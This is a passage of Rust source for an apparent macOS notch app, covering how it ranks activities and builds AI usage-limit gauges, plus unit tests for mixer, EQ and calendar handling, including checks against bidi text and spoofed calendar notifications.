        if n.source == "agent" && n.title.ends_with(" finished") {
            let id = n.group.as_deref()?.strip_prefix("agent-")?;
            return crate::agent::activity::valid_session_id(id).then_some(BannerAction::ReadReply);
        }
        (n.source == "calendar" && self.pomodoro.is_focus_running())
            .then_some(BannerAction::PauseFocus)
    }

    /// What the closed notch shows, and what it shows beside that.
    ///
    /// A pending approval, then a banner, then a peek, take the notch
    /// alone. Otherwise
    /// the running activities are ranked by `settings.notch.order` (those in
    /// `hidden` left out): the first is shown, and with `two_places` the
    /// second beside it.
    fn compact(
        &self,
        pomodoro: &PomodoroView,
        media: &Option<MediaView>,
        inbox: &InboxView,
        agents: &AgentsView,
        caffeine: &CaffeineView,
        now: u64,
    ) -> (CompactView, Option<CompactView>, Option<CompactPair>) {
        let view = |kind, title: &str, value: &str| CompactView {
            kind,
            title: title.to_string(),
            value: value.to_string(),
            ends_at_ms: None,
            total_secs: None,
            count: 0,
            peek: None,
            gauges: Vec::new(),
            camera_too: false,
        };
        if let Some(request) = agents.pending.first() {
            let approval = CompactView {
                count: agents.pending.len() as u32,
                ends_at_ms: Some(request.expires_ms),
                total_secs: Some(self.settings.agent.approval_timeout_secs as u32),
                ..view(ActivityKind::Approval, &request.project, &request.tool_name)
            };
            return (approval, None, None);
        }
        if let Some(banner) = &inbox.banner {
            return (
                view(ActivityKind::Banner, &banner.title, &banner.source),
                None,
                None,
            );
        }
        // A peek (a new song, a countdown about to end, a wellbeing nudge)
        // has the notch to itself for its few seconds.
        if let Some(peek) = self.peek_view(pomodoro, media) {
            return (peek, None, None);
        }
        let mut live: Vec<CompactView> = Vec::new();
        if let Some(name) = self.meeting.current_name() {
            let m = self.meeting.view();
            let value = if m.run_state == MeetingRun::Paused {
                "Paused".to_string()
            } else {
                String::new()
            };
            live.push(CompactView {
                ends_at_ms: m.ends_at_ms,
                ..view(ActivityKind::Meeting, name, &value)
            });
        }
        if let Some(event) = self.calendar.imminent(now) {
            live.push(CompactView {
                ends_at_ms: Some(event.start_ms),
                ..view(ActivityKind::Calendar, &event.title, "")
            });
        }
        let timer = self.timer.view();
        if matches!(timer.run_state, TimerRun::Running | TimerRun::Paused) {
            let value = if timer.run_state == TimerRun::Paused {
                mmss(timer.remaining_secs)
            } else {
                String::new()
            };
            live.push(CompactView {
                ends_at_ms: timer.ends_at_ms,
                total_secs: Some(timer.duration_secs),
                ..view(ActivityKind::Timer, "Timer", &value)
            });
        }
        if pomodoro.phase != Phase::Idle {
            let value = if pomodoro.ends_at_ms.is_some() {
                String::new()
            } else {
                mmss(pomodoro.remaining_secs)
            };
            live.push(CompactView {
                ends_at_ms: pomodoro.ends_at_ms,
                total_secs: Some(pomodoro.total_secs),
                ..view(ActivityKind::Pomodoro, phase_label(pomodoro.phase), &value)
            });
        }
        if self.mic_in_use && self.settings.notch.mic_in_use {
            live.push(view(ActivityKind::Mic, "Microphone", ""));
        }
        if self.camera_in_use && self.settings.notch.camera_in_use {
            live.push(view(ActivityKind::Camera, "Camera", ""));
        }
        if let Some(m) = media.as_ref().filter(|m| m.playing) {
            live.push(view(ActivityKind::Media, &m.title, &m.artist));
        }
        if caffeine.mode != AwakeMode::Off {
            let value = if caffeine.lid == LidState::On {
                "lid"
            } else {
                ""
            };
            live.push(CompactView {
                ends_at_ms: caffeine.until_ms,
                ..view(ActivityKind::Caffeine, "Awake", value)
            });
        }
        let working: Vec<&AgentSession> = agents
            .sessions
            .iter()
            .filter(|s| s.status == AgentStatus::Working)
            .collect();
        if let Some(session) = working.first() {
            live.push(CompactView {
                count: working.len() as u32,
                ..view(ActivityKind::Agent, &session.project, "working")
            });
        }
        if let Some(d) = day::today(&self.settings.day, now, self.utc_offset_secs) {
            live.push(CompactView {
                ends_at_ms: Some(d.end_ms),
                total_secs: Some(((d.end_ms - d.start_ms) / 1000) as u32),
                ..view(ActivityKind::Day, "Day", "")
            });
        }
        if let Some(g) = self.body.first_empty() {
            let value = if g.empty_at_ms.is_none() {
                format!("{}%", g.percent())
            } else {
                String::new()
            };
            live.push(CompactView {
                ends_at_ms: g.empty_at_ms,
                total_secs: Some((g.span_ms / 1000) as u32),
                ..view(ActivityKind::Body, g.title, &value)
            });
        }
        let notch = &self.settings.notch;
        live.retain(|c| !notch.hidden.contains(&c.kind));
        // Both on (a video call) is one thing to say: one place, the
        // microphone's rank.
        if live.iter().any(|c| c.kind == ActivityKind::Camera) {
            if let Some(mic) = live.iter_mut().find(|c| c.kind == ActivityKind::Mic) {
                mic.camera_too = true;
                mic.title = "Microphone and camera".into();
                live.retain(|c| c.kind != ActivityKind::Camera);
            }
        }
        live.sort_by_key(|c| {
            notch
                .order
                .iter()
                .position(|k| *k == c.kind)
                .unwrap_or(usize::MAX)
        });
        let pick = |live: Vec<CompactView>| {
            let mut live = live.into_iter();
            let first = live
                .next()
                .unwrap_or_else(|| view(ActivityKind::Idle, "", ""));
            // The gauges fill both sides, so they never share the notch.
            let second = if first.kind == ActivityKind::Usage {
                None
            } else {
                live.find(|c| c.kind != ActivityKind::Usage)
                    .filter(|_| notch.two_places)
            };
            (first, second)
        };
        // The usage gauges of the AI app in front come right after what
        // other people wait on (a meeting, an event about to start).
        let Some(gauge) = self.usage_gauge(now) else {
            let (first, second) = pick(live);
            return (first, second, None);
        };
        let mut with = live.clone();
        let at = with
            .iter()
            .take_while(|c| matches!(c.kind, ActivityKind::Meeting | ActivityKind::Calendar))
            .count();
        with.insert(at, gauge);
        let (first, second) = pick(with);
        if first.kind != ActivityKind::Usage {
            return (first, second, None);
        }
        let (compact, compact_secondary) = pick(live);
        (
            first,
            second,
            Some(CompactPair {
                compact,
                compact_secondary,
            }),
        )
    }

    /// Whose usage the closed notch shows for the app in front: Claude for
    /// the Claude desktop app, Codex for OpenAI's app, and for any other
    /// app (a terminal, an editor) the agent of its most recent session.
    pub fn gauge_agent(&self) -> Option<Agent> {
        if !self.settings.agent.enabled || !self.settings.agent.usage_gauges {
            return None;
        }
        let front = self.front_app.as_deref()?;
        if CLAUDE_APPS.contains(&front) {
            return Some(Agent::Claude);
        }
        // Beta: the Codex gauges are unit-tested only; not yet seen in the
        // running app against a real Codex session (Settings tags it Beta).
        let codex = self.settings.agent.codex_usage;
        if CODEX_APPS.contains(&front) {
            return codex.then_some(Agent::Codex);
        }
        let antigravity = self.settings.agent.antigravity_usage;
        if ANTIGRAVITY_APPS.contains(&front) {
            return antigravity.then_some(Agent::Antigravity);
        }
        let session = self
            .agents
            .sessions()
            .iter()
            .filter(|s| s.status != AgentStatus::Ended && s.app.as_deref() == Some(front))
            // With the front tab known, only a session on that tab counts: a
            // plain shell tab beside a Claude tab shows the normal notch.
            .filter(|s| self.front_tty.is_none() || s.tty == self.front_tty)
            // An editor window names its folder; match it against the cwd's
            // last component. shortcut: two windows on same-named folders
            // both match; a per-window id would need the editor's help.
            .filter(|s| {
                self.front_window
                    .as_ref()
                    .is_none_or(|w| !w.is_empty() && s.project == *w)
            })
            .max_by_key(|s| s.last_event_ms);
        // A terminal with no session heard from shows nothing: falling back
        // to Claude put Claude's gauges over every terminal (reported Dec 2026).
        let session = session?;
        match session.id.split_once(':').map(|(p, _)| p) {
            Some("codex") => codex.then_some(Agent::Codex),
            Some("antigravity") => antigravity.then_some(Agent::Antigravity),
            Some(_) => None,
            None => Some(Agent::Claude),
        }
    }

    /// The terminal account's two windows: its status line and the Claude
    /// Code login reading. The status line is re-sent by idle sessions with
    /// the numbers of their last answer, so arriving later does not make it
    /// newer: a login reading from the last 10 minutes comes first, the
    /// status line fills its gaps, an older login reading fills the rest.
    fn terminal_windows(
        &self,
        snap: &UsageSnapshot,
        now: u64,
    ) -> (Option<RateWindow>, Option<RateWindow>) {
        let status = WebReading {
            five_hour: snap.five_hour.clone(),
            seven_day: snap.seven_day.clone(),
            updated_ms: snap.updated_ms,
            error: None,
        };
        let fresh = |r: &&WebReading| now.saturating_sub(r.updated_ms) <= 600_000;
        let oauth = self.oauth_usage.as_ref().filter(|r| r.updated_ms != 0);
        let sources: Vec<&WebReading> = [oauth.filter(fresh), Some(&status), oauth]
            .into_iter()
            .flatten()
            .collect();
        // A window whose reset has passed gives way to a later source that
        // has the new one; only when none does is it shown at 0 %.
        let pick = |f: fn(&WebReading) -> &Option<RateWindow>| {
            let current = |w: &&RateWindow| !w.resets_at_ms.is_some_and(|r| r <= now);
            sources
                .iter()
                .find_map(|r| f(r).as_ref().filter(current).cloned())
                .or_else(|| sources.iter().find_map(|r| f(r).clone()))
                .map(|w| crate::usage::reset_if_passed(w, now))
        };
        (pick(|r| &r.five_hour), pick(|r| &r.seven_day))
    }

    /// The two gauges for `gauge_agent`, or nothing while its limits are
    /// unknown.
    fn usage_gauge(&self, now: u64) -> Option<CompactView> {
        let agent = self.gauge_agent()?;
        let snap = self.usage.snapshot(now);
        let gauge = |mins: u32, used: f32, resets: Option<u64>| LimitGauge {
            // Whole days or hours, written without `is_multiple_of` (newer
            // than the oldest supported Rust) or `%` (Clippy asks for it).
            label: if mins / 1440 * 1440 == mins {
                format!("{}d", mins / 1440)
            } else if mins / 60 * 60 == mins {
                format!("{}h", mins / 60)
            } else {
                format!("{mins}m")
            },
            used_pct: if resets.is_some_and(|r| r <= now) {
                0.0
            } else {
                used.clamp(0.0, 100.0)
            },
            resets_at_ms: resets.filter(|r| *r > now),
            window_mins: mins,
            mark: None,
        };
        let mut group_title: Option<String> = None;
        let gauges: Vec<LimitGauge> = match agent {
            Agent::Claude => {
                // The desktop app: the account it is signed in to (the
                // active Claude.ai one), else the terminal's status line.
                // A terminal: the status line first.
                let desktop = self
                    .front_app
                    .as_deref()
                    .is_some_and(|f| CLAUDE_APPS.contains(&f));
                // Each source belongs to one account, and nothing says the
                // desktop app and the terminal use the same one, so neither
                // borrows the other's numbers. The desktop app: its
                // Claude.ai account, else its own status line. A terminal:
                // its status line and Claude Code's login reading, the newer
                // first for each window.
                let both = |r: &WebReading| {
                    (r.five_hour.is_some() || r.seven_day.is_some())
                        .then(|| (r.five_hour.clone(), r.seven_day.clone()))
                };
                let (five, seven) = if desktop {
                    self.settings
                        .agent
                        .web_active
                        .as_ref()
                        .and_then(|id| self.web_usage.get(id))
                        .and_then(both)
                        .or_else(|| self.desktop_status.as_ref().and_then(both))?
                } else {
                    let (five, seven) = self.terminal_windows(&snap, now);
                    if five.is_none() && seven.is_none() {
                        return None;
                    }
                    (five, seven)
                };
                [(300, five), (10_080, seven)]
                    .into_iter()
                    .filter_map(|(m, w)| w.map(|w| gauge(m, w.used_pct, w.resets_at_ms)))
                    .collect()
            }
            Agent::Codex => {
                let limits = snap.codex.as_ref()?;
                let mut windows: Vec<_> = [&limits.primary, &limits.secondary]
                    .into_iter()
                    .flatten()
                    .collect();
                windows.sort_by_key(|w| w.window_mins);
                windows
                    .into_iter()
                    .map(|w| gauge(w.window_mins, w.used_pct, w.resets_at_ms))
                    .collect()
            }
            Agent::Antigravity => {
                // Both model groups, one each side: each its window closest
                // to the limit (a window past its reset counts as unused),
                // marked with the group's initial.
                let current = |w: &&crate::usage::LimitWindow| {
                    if w.resets_at_ms.is_some_and(|r| r <= now) {
                        0.0
                    } else {
                        w.used_pct
                    }
                };
                let groups = &snap.antigravity.as_ref()?.groups;
                group_title = Some("Antigravity".into());
                groups
                    .iter()
                    .take(2)
                    .filter_map(|g| {
                        let w = [&g.primary, &g.secondary]
                            .into_iter()
                            .flatten()
                            .max_by(|a, b| current(a).total_cmp(&current(b)))?;
                        let mut gauge = gauge(w.window_mins, w.used_pct, w.resets_at_ms);
                        gauge.label = format!("{} {}", g.name, gauge.label);
                        gauge.mark = g.name.chars().next().map(|c| c.to_uppercase().collect());
                        Some(gauge)
                    })
                    .collect()
            }
        };
        if gauges.is_empty() {
            return None;
        }
        Some(CompactView {
            kind: ActivityKind::Usage,
            title: group_title.unwrap_or_else(|| {
                match agent {
                    Agent::Codex => "Codex",
                    _ => "Claude",
                }
                .to_string()
            }),
            value: String::new(),
            ends_at_ms: None,
            total_secs: None,
            count: 0,
            peek: None,
            gauges,
            camera_too: false,
        })
    }
}

#[cfg(test)]
mod tests {
    fn app(id: &str, level: u8) -> MixerApp {
        MixerApp {
            bundle_id: id.into(),
            level,
            ..Default::default()
        }
    }

    #[test]
    fn mixer_apps_are_clamped_deduplicated_and_validated() {
        let m = MixerConfig {
            apps: vec![
                app("com.a", 200),
                app("", 10),
                app("pid:12", 10),
                app("com.b", 100),
                MixerApp {
                    eq: Some(EqPreset::Custom),
                    ..app("com.c", 100)
                },
                app("com.a", 40),
                MixerApp {
                    muted: true,
                    eq: Some(EqPreset::Vocal),
                    ..app("com.d", 100)
                },
            ],
        }
        .normalized();
        assert_eq!(
            m.apps,
            vec![
                app("com.a", 40),
                MixerApp {
                    muted: true,
                    eq: Some(EqPreset::Vocal),
                    ..app("com.d", 100)
                },
            ],
            "the latest of a duplicate kept; no bundle id, a pid key and defaults dropped"
        );
    }

    #[test]
    fn mixer_custom_bands_are_clamped_or_dropped() {
        let custom = |id: &str, bands: Vec<i32>| MixerApp {
            eq: Some(EqPreset::Custom),
            bands: Some(bands),
            ..app(id, 100)
        };
        let m = MixerConfig {
            apps: vec![
                custom("com.a", vec![40, -40, 3, 0, 0, 0, 0, 0, 0, 12]),
                custom("com.b", vec![1, 2, 3]),
                MixerApp {
                    level: 50,
                    ..custom("com.c", vec![1; 11])
                },
                MixerApp {
                    bands: Some(vec![5; 10]),
                    ..app("com.d", 40)
                },
                MixerApp {
                    eq: Some(EqPreset::Flat),
                    ..app("com.e", 100)
                },
            ],
        }
        .normalized();
        assert_eq!(
            m.apps,
            vec![
                custom("com.a", vec![12, -12, 3, 0, 0, 0, 0, 0, 0, 12]),
                app("com.c", 50),
                app("com.d", 40),
                MixerApp {
                    eq: Some(EqPreset::Flat),
                    ..app("com.e", 100)
                },
            ],
            "clamped; a wrong count drops the custom EQ (and a then-default entry); bands without custom go; off for this app is kept"
        );
        let bad: MixerConfig = serde_json::from_str(
            r#"{"apps":[{"bundle_id":"com.a","eq":"custom","bands":"loud"},{"bundle_id":"com.b","eq":"custom","bands":[1,2,3,4,5,6,7,8,9,10]}]}"#,
        )
        .unwrap();
        assert_eq!(bad.apps.len(), 1, "a corrupt entry goes alone");
        let mut c = Core::default();
        let mut s = c.settings().clone();
        s.mixer = bad;
        c.apply(
            Input::Command(Command::SetSettings {
                settings: Box::new(s),
            }),
            0,
        );
        let back = Core::new(c.persisted());
        assert_eq!(
            back.settings().mixer.apps,
            vec![custom("com.b", (1..=10).collect())],
            "survives a restart"
        );
    }

    #[test]
    fn mixer_keeps_the_newest_fifty() {
        let apps = (0..60).map(|i| app(&format!("com.app{i}"), 50)).collect();
        let m = MixerConfig { apps }.normalized();
        assert_eq!(m.apps.len(), MIXER_MAX_APPS);
        assert_eq!(m.apps[0].bundle_id, "com.app10", "the oldest went");
        assert_eq!(m.apps[49].bundle_id, "com.app59");
    }

    #[test]
    fn mixer_drops_only_a_corrupt_entry() {
        let m: MixerConfig = serde_json::from_str(
            r#"{"apps":[{"bundle_id":"com.a","level":"loud"},{"bundle_id":"com.b","level":30,"eq":"bass_boost"},7]}"#,
        )
        .unwrap();
        assert_eq!(
            m.apps,
            vec![MixerApp {
                eq: Some(EqPreset::BassBoost),
                ..app("com.b", 30)
            }]
        );
        let bad: MixerConfig = serde_json::from_str(r#"{"apps":"nope"}"#).unwrap();
        assert!(bad.apps.is_empty());
        let c = Core::default();
        assert!(c.settings().mixer.apps.is_empty(), "nothing by default");
    }

    #[test]
    fn mixer_apps_survive_a_restart() {
        let mut c = Core::default();
        let mut s = c.settings().clone();
        s.mixer.apps = vec![app("com.spotify.client", 30)];
        c.apply(
            Input::Command(Command::SetSettings {
                settings: Box::new(s),
            }),
            0,
        );
        let back = Core::new(c.persisted());
        assert_eq!(
            back.settings().mixer.apps,
            vec![app("com.spotify.client", 30)]
        );
    }

    #[test]
    fn eq_defaults_off_flat_and_ten_zero_bands() {
        let c = Core::default();
        let eq = &c.settings().eq;
        assert!(!eq.enabled);
        assert_eq!(eq.preset, EqPreset::Flat);
        assert_eq!(eq.bands, vec![0; EQ_BANDS]);
    }

    #[test]
    fn eq_bands_are_clamped_and_made_ten() {
        let mut c = Core::default();
        let mut s = c.settings().clone();
        s.eq = EqConfig {
            enabled: true,
            preset: EqPreset::Custom,
            bands: vec![40, -40, 3, -12, 12],
        };
        c.apply(
            Input::Command(Command::SetSettings {
                settings: Box::new(s.clone()),
            }),
            0,
        );
        assert_eq!(
            c.settings().eq.bands,
            vec![12, -12, 3, -12, 12, 0, 0, 0, 0, 0]
        );
        s.eq.bands = vec![1; 14];
        c.apply(
            Input::Command(Command::SetSettings {
                settings: Box::new(s),
            }),
            0,
        );
        assert_eq!(c.settings().eq.bands, vec![1; EQ_BANDS]);
    }

    #[test]
    fn eq_unknown_preset_loads_as_custom_and_keeps_its_bands() {
        let eq: EqConfig = serde_json::from_str(
            r#"{"enabled":true,"preset":"jazz","bands":[2,2,2,2,2,2,2,2,2,2]}"#,
        )
        .unwrap();
        assert_eq!(eq.preset, EqPreset::Custom);
        assert_eq!(eq.bands, vec![2; EQ_BANDS]);
        // Saved by an old build: no `eq` at all.
        let old: Settings = serde_json::from_str("{}").unwrap();
        let c = Core::new(Persisted {
            settings: old,
            ..Default::default()
        });
        assert_eq!(c.settings().eq.bands, vec![0; EQ_BANDS]);
    }

    #[test]
    fn eq_round_trips_through_json() {
        let eq = EqConfig {
            enabled: true,
            preset: EqPreset::TrebleBoost,
            bands: vec![0, 0, 0, 0, 0, 1, 2, 4, 5, 6],
        };
        let back: EqConfig = serde_json::from_str(&serde_json::to_string(&eq).unwrap()).unwrap();
        assert_eq!(back, eq);
        assert_eq!(
            serde_json::to_value(EqPreset::BassBoost).unwrap(),
            "bass_boost"
        );
    }

    use super::*;
    use serde_json::json;

    const T0: u64 = 1_700_000_000_000;

    fn core() -> Core {
        Core::default()
    }

    fn cmd(core: &mut Core, command: Command, now: u64) -> Vec<Effect> {
        core.apply(Input::Command(command), now)
    }

    /// The lid choice saved, then keep awake turned on: how closed-lid mode
    /// is started.
    fn start_lid(core: &mut Core, now: u64) -> Vec<Effect> {
        cmd(core, Command::CaffeineLid { on: true }, now);
        cmd(core, Command::CaffeineToggle, now)
    }

    fn hook(core: &mut Core, value: serde_json::Value, now: u64) -> (HookOutcome, Vec<Effect>) {
        core.hook(&value.to_string(), now)
    }

    fn permission(core: &mut Core, session: &str, command: &str, now: u64) -> String {
        let (outcome, _) = hook(
            core,
            json!({"hook_event_name":"PermissionRequest","session_id":session,"cwd":"/work/api",
                   "tool_name":"Bash","tool_input":{"command":command}}),
            now,
        );
        match outcome {
            HookOutcome::Pending(id) => id,
            other => panic!("expected a pending request, got {other:?}"),
        }
    }

    fn text(s: &str) -> Input {
        Input::ClipCaptured(ClipCapture {
            kind: ClipKind::Text,
            text: s.into(),
            source_app: Some("Notes".into()),
            concealed: false,
            image_path: None,
            rich_path: None,
        })
    }

    fn note(title: &str, priority: Priority) -> NotificationInput {
        NotificationInput {
            source: "test".into(),
            title: title.into(),
            body: "b".into(),
            priority,
            group: None,
            ttl_secs: None,
        }
    }

    fn uses(core: &Core, feature: Feature) -> u32 {
        core.view(T0)
            .analytics
            .iter()
            .find(|f| f.feature == feature.name())
            .map_or(0, |f| f.count)
    }

    fn event(id: &str, title: &str, start: u64, mins: u64) -> crate::calendar::EventInput {
        crate::calendar::EventInput {
            id: id.into(),
            title: title.into(),
            start_ms: start,
            end_ms: start + mins * 60_000,
            ..Default::default()
        }
    }

    fn with_calendar() -> Core {
        let mut c = core();
        let mut settings = c.settings().clone();
        settings.calendar.enabled = true;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(settings),
            },
            T0,
        );
        c
    }

    #[test]
    fn a_calendar_event_is_announced_before_and_at_its_start() {
        let mut c = with_calendar();
        let start = T0 + 30 * 60_000;
        let mut standup = event("e1", "Stand-up", start, 15);
        standup.location = "Room 3".into();
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![standup, event("e2", "Review", start + 3_600_000, 30)],
            },
            T0,
        );
        let v = c.view(T0);
        assert_eq!(v.calendar.events.len(), 2);
        assert_eq!(v.compact.kind, ActivityKind::Idle);
        assert_eq!(c.next_deadline(), Some(start - 5 * 60_000));

        let at = start - 5 * 60_000;
        c.apply(Input::Tick, at);
        let v = c.view(at);
        let banner = v.inbox.banner.expect("a reminder is showing");
        assert_eq!(
            (
                banner.source.as_str(),
                banner.title.as_str(),
                banner.body.as_str()
            ),
            ("calendar", "Stand-up", "Starts in 5 min \u{b7} Room 3")
        );
        assert_eq!(banner.priority, Priority::High);
        assert_eq!(
            banner.open,
            Some(OpenTarget::Tab {
                tab: "calendar".into(),
                pane: Some(format!("{start}-e1"))
            }),
            "a click on the notice opens that event in the Calendar tab"
        );
        assert_eq!(uses(&c, Feature::CalendarAlert), 1);

        // With the banner answered, the closed notch counts down to the start.
        cmd(&mut c, Command::NotifyDismissBanner, at + 1000);
        let v = c.view(at + 1000);
        assert_eq!(v.compact.kind, ActivityKind::Calendar);
        assert_eq!(v.compact.title, "Stand-up");
        assert_eq!(v.compact.ends_at_ms, Some(start));

        c.apply(Input::Tick, start);
        let v = c.view(start);
        let banner = v.inbox.banner.expect("the start is announced");
        assert_eq!(banner.body, "Starting now \u{b7} Room 3");
        let about_standup = v.inbox.history.iter().filter(|n| n.title == "Stand-up");
        assert_eq!(about_standup.count(), 1, "the start replaces the reminder");
        cmd(&mut c, Command::NotifyDismissBanner, start + 1000);
        assert_ne!(c.view(start + 1000).compact.kind, ActivityKind::Calendar);
    }

    #[test]
    fn a_calendar_reminder_is_shown_during_a_focus_session() {
        let mut c = with_calendar();
        cmd(&mut c, Command::PomodoroToggle, T0);
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![event("e1", "Stand-up", T0 + 10 * 60_000, 15)],
            },
            T0,
        );
        c.apply(Input::Tick, T0 + 5 * 60_000);
        let v = c.view(T0 + 5 * 60_000);
        assert!(v.inbox.dnd, "focus is holding lesser notifications");
        assert_eq!(v.inbox.banner.map(|b| b.title), Some("Stand-up".into()));
    }

    #[test]
    fn calendar_events_are_ignored_while_off_and_forgotten_when_turned_off() {
        let mut c = core();
        let events = vec![event("e1", "Stand-up", T0 + 10 * 60_000, 15)];
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: events.clone(),
            },
            T0,
        );
        assert!(c.view(T0).calendar.events.is_empty());
        assert_eq!(c.next_deadline(), None);

        let mut c = with_calendar();
        cmd(&mut c, Command::CalendarEvents { events }, T0);
        assert_eq!(c.view(T0).calendar.events.len(), 1);
        let mut settings = c.settings().clone();
        settings.calendar.enabled = false;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(settings),
            },
            T0,
        );
        assert!(c.view(T0).calendar.events.is_empty());
        assert_eq!(c.next_deadline(), None);
    }

    #[test]
    fn an_opened_event_is_shown_in_full_until_closed_deleted_or_turned_off() {
        let mut c = with_calendar();
        let start = T0 + 30 * 60_000;
        let events = vec![event("e1", "Stand-up", start, 15)];
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: events.clone(),
            },
            T0,
        );
        let detail: Command = serde_json::from_value(json!({
            "cmd": "calendar_detail",
            "detail": {"id": "e1", "title": "Stand-up", "start_ms": start, "end_ms": start + 900_000,
                       "notes": "Agenda\n\n\n\u{202E}line two", "url": "https://meet.example/abc",
                       "attendees": [{"name": "Ann", "status": "accepted", "me": true},
                                     {"name": "Bo", "status": "maybe-later"}],
                       "can_edit": true, "recurring": true}
        }))
        .expect("parses");
        cmd(&mut c, detail, T0);
        let d = c.view(T0).calendar.detail.expect("shown");
        assert_eq!(
            d.notes, "Agenda\n\n\u{FFFD}line two",
            "blank runs collapse, bidi is replaced"
        );
        assert_eq!(d.url, "https://meet.example/abc");
        assert_eq!(
            d.attendees[1].status,
            crate::calendar::AttendeeStatus::Unknown
        );
        assert!(d.can_edit && d.recurring);
        assert!(c.view(T0).calendar.events.len() == 1);

        cmd(&mut c, Command::CalendarDetailClose, T0);
        assert_eq!(c.view(T0).calendar.detail, None);

        // Deleted in the calendar (or here): the next read closes its page.
        cmd(&mut c, detail_cmd("e1", start), T0);
        assert!(c.view(T0).calendar.detail.is_some());
        cmd(&mut c, Command::CalendarEvents { events: vec![] }, T0);
        assert_eq!(c.view(T0).calendar.detail, None);

        // Turning the calendar off forgets it, and nothing is taken meanwhile.
        cmd(&mut c, Command::CalendarEvents { events }, T0);
        cmd(&mut c, detail_cmd("e1", start), T0);
        set(&mut c, |s| s.calendar.enabled = false);
        assert_eq!(c.view(T0).calendar.detail, None);
        cmd(&mut c, detail_cmd("e1", start), T0);
        assert_eq!(c.view(T0).calendar.detail, None);
        // The detail is never saved.
        assert!(!serde_json::to_string(&c.persisted())
            .unwrap()
            .contains("Stand-up"));
    }

    #[test]
    fn the_calendar_tab_browses_past_days_without_touching_the_alerts() {
        let mut c = with_calendar();
        let day = 86_400_000;
        let past = T0 - 3 * day;
        let next = T0 + 30 * 60_000;
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![event("soon", "Stand-up", next, 15)],
            },
            T0,
        );
        let range: Command = serde_json::from_value(json!({
            "cmd": "calendar_range", "from_ms": T0 - 7 * day, "to_ms": T0 + 14 * day,
            "events": [
                {"id": "old", "title": "Retro\u{202E}", "start_ms": past, "end_ms": past + 1_800_000},
                {"id": "soon", "title": "Stand-up", "start_ms": next, "end_ms": next + 900_000},
                {"id": "holiday", "title": "Holiday", "start_ms": T0 - 3_600_000,
                 "end_ms": T0 + 20 * 3_600_000, "all_day": true},
            ]
        }))
        .expect("parses");
        cmd(&mut c, range, T0);
        let v = c.view(T0).calendar;
        let r = v.range.expect("browsing");
        assert_eq!(
            r.events.iter().map(|e| e.id.as_str()).collect::<Vec<_>>(),
            ["old", "holiday", "soon"],
            "ended and all-day events are listed too"
        );
        assert!(r.events[1].all_day);
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![crate::calendar::EventInput {
                    all_day: true,
                    ..event("holiday", "Holiday", T0 - 3_600_000, 1200)
                }],
            },
            T0,
        );
        assert!(
            c.view(T0).calendar.events.is_empty(),
            "an all-day event is never announced"
        );
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![event("soon", "Stand-up", next, 15)],
            },
            T0,
        );
        assert_eq!(
            r.events[0].title, "Retro\u{FFFD}",
            "sanitized like the rest"
        );
        assert_eq!(
            v.events.iter().map(|e| e.id.as_str()).collect::<Vec<_>>(),
            ["soon"],
            "the alerts' list is its own"
        );

        // A past event opened from the window stays open while it is there.
        cmd(&mut c, detail_cmd("old", past), T0);
        assert!(c.view(T0).calendar.detail.is_some());
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![event("soon", "Stand-up", next, 15)],
            },
            T0,
        );
        assert!(
            c.view(T0).calendar.detail.is_some(),
            "a re-read of what is coming does not close it"
        );

        cmd(&mut c, Command::CalendarRangeClose, T0);
        assert_eq!(c.view(T0).calendar.range, None);
        assert_eq!(c.view(T0).calendar.events.len(), 1);
        assert!(
            c.view(T0).calendar.detail.is_none(),
            "the past event's page goes with the window that held it"
        );
    }

    fn detail_cmd(id: &str, start: u64) -> Command {
        Command::CalendarDetail {
            detail: Box::new(crate::calendar::EventDetailInput {
                id: id.into(),
                title: "Stand-up".into(),
                start_ms: start,
                end_ms: start + 900_000,
                ..Default::default()
            }),
        }
    }

    #[test]
    fn the_socket_cannot_open_or_change_an_event() {
        // Only the shell's own commands carry calendar details; a script's
        // notification posing as one opens nothing (see above), and no
        // socket request reaches `Command` at all.
        let n: Result<crate::ipc::Request, _> = serde_json::from_value(json!({
            "type": "calendar_detail", "detail": {"id": "e1"}
        }));
        assert!(n.is_err());
    }

    #[test]
    fn a_codex_reading_from_the_future_does_not_hold_off_later_ones() {
        use crate::usage::{AgentLimits, LimitWindow};
        let reading = |updated_ms, pct| AgentLimits {
            primary: Some(LimitWindow {
                used_pct: pct,
                window_mins: 300,
                resets_at_ms: None,
            }),
            secondary: None,
            updated_ms,
        };
        let mut c = core();
        c.apply(Input::CodexLimits(reading(T0 + 365 * 86_400_000, 10.0)), T0);
        c.apply(
            Input::CodexLimits(reading(T0 + 120_000, 20.0)),
            T0 + 120_000,
        );
        let codex = c.view(T0 + 120_000).usage.codex.expect("read");
        assert_eq!(codex.primary.map(|p| p.used_pct), Some(20.0));
    }

    #[test]
    fn a_script_cannot_post_as_the_calendar() {
        let mut c = core();
        let mut fake = note("Board meeting", Priority::High);
        fake.source = "calendar".into();
        c.apply(Input::ExternalNotify(fake), T0);
        let banner = c.view(T0).inbox.banner.expect("shown");
        assert_eq!(banner.source, "calendar (script)");
        assert_eq!(banner.open, None);
    }

    #[test]
    fn the_calendar_command_and_settings_have_the_wire_format_the_shell_sends() {
        let command: Command = serde_json::from_value(json!({
            "cmd": "calendar_events",
            "events": [{"id": "e1", "title": "Stand-up", "start_ms": 10, "end_ms": 20,
                        "all_day": false, "calendar": "Work", "color": "#FF3B30", "location": ""}]
        }))
        .expect("parses");
        let Command::CalendarEvents { events } = command else {
            panic!("wrong command");
        };
        assert_eq!(
            (events[0].id.as_str(), events[0].calendar.as_str()),
            ("e1", "Work")
        );
        // Settings saved before the calendar existed still load, with it off.
        let old: Settings = serde_json::from_value(json!({"general": {}})).expect("loads");
        assert!(!old.calendar.enabled);
        assert_eq!(old.calendar.alert_minutes, 5);
    }

    fn set(c: &mut Core, change: impl FnOnce(&mut Settings)) {
        let mut settings = c.settings().clone();
        change(&mut settings);
        cmd(
            c,
            Command::SetSettings {
                settings: Box::new(settings),
            },
            T0,
        );
    }

    fn kinds(v: &ViewModel) -> (ActivityKind, Option<ActivityKind>) {
